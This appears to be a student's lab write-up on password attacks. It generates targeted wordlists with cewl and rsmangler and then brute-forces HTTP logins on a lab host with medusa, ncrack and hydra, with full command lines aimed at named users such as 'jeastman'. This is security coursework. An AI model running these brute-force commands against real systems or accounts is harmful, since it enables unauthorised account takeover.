* 3/5/2021, Lab 4.1 ==> No need for understanding here, let's jump straight in! 
## Using CEWL (cewl) 
* This is a custom wordlist generator, in which more information can be found [here ](https://tools.kali.org/password-attacks/cewl) OR by using cewl --help. I'm not trying to be lazy here, but everyone can interpret this one differently.
## Using rsmangler 
* You can run **man rsmangler**, as you will have to use cewl to pick every word (and maybe even numbers!) and condense it to no more than 5 words total. 
* The specific syntax I used for this is: **rsmangler --file <filename>.txt -p -m 9 -x 12 -o mangled<name>.txt**, which when used correctly (with filler) includes **rsmangler --file duanepass.txt -p -m 9-x 12 -o mangledduane.txt**, where you can do the same thing with Joe Eastman, Devin Paden, and Adam Goldstein. If you run wc -l mangled<name>.txt, you can find out how many lines there are in total, as you want to keep it under 1500 entries if possible. 
## Medusa, NCRACK, Hydra
### Medusa
* For this one, the syntax is **medusa -h 192.168.4.246 -u <user> -P mangled<name>.txt -M <method> **(-h depicts the host, as an example). With filler, it would look look (for Eastman, as an example): **medusa -h 192.168.4.246 -u jeastman -P mangledjoe.txt -M http**[This runs it for user jeastman while using Password file (-P) we specified as mangled<name>, and an HTTP method (-M)
### NCRACK
* For this one, the initial syntax is: ncrack -v --user <username> -P mangled<name>.txt http://192.168.4.246, but for someone (or rather, against someone) like Eastman, it would run like: ncrack -v --user jeastman -P mangledjoe.txt http://192.168.4.246
### Hydra
* Lastly, but not least, the syntax for hydra (that I used) included: hydra -l <username> -P mangled<name>.txt http-get://192.168.4.246 -V (If you run into issues, -I will help you skip hydra restore) 
* Joe Eastman, for example, would have to deal with this: hydra -l jeastman -P mangledjoe.txt http-get://192.168.4.246 -V -I (-I is to skip hydra restore if prompted)

